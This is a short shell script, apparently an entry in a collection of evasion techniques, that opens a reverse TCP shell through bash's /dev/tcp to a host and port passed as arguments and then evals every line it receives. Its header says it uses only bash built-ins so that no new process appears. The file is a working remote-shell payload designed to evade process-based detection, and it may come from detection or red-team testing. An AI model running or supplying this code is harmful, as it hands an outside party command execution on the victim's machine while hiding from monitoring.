#!/bin/sh
# @file bash-builtins-only.sh
# @brief Bash moves the connection over its own descriptors and runs only its own built-in commands: no process is created or replaced after that.
# @author Santiago Caicedo
#
# source: docs/evasion.md, a process that starts nothing
# mode: reverse-tcp
# needs: bash
# command: builtin
# expect: none
# gap: moments

exec bash -c "exec 0<>/dev/tcp/$1/$2 1>&0 2>&0; while read -r line; do eval \"\$line\"; done"
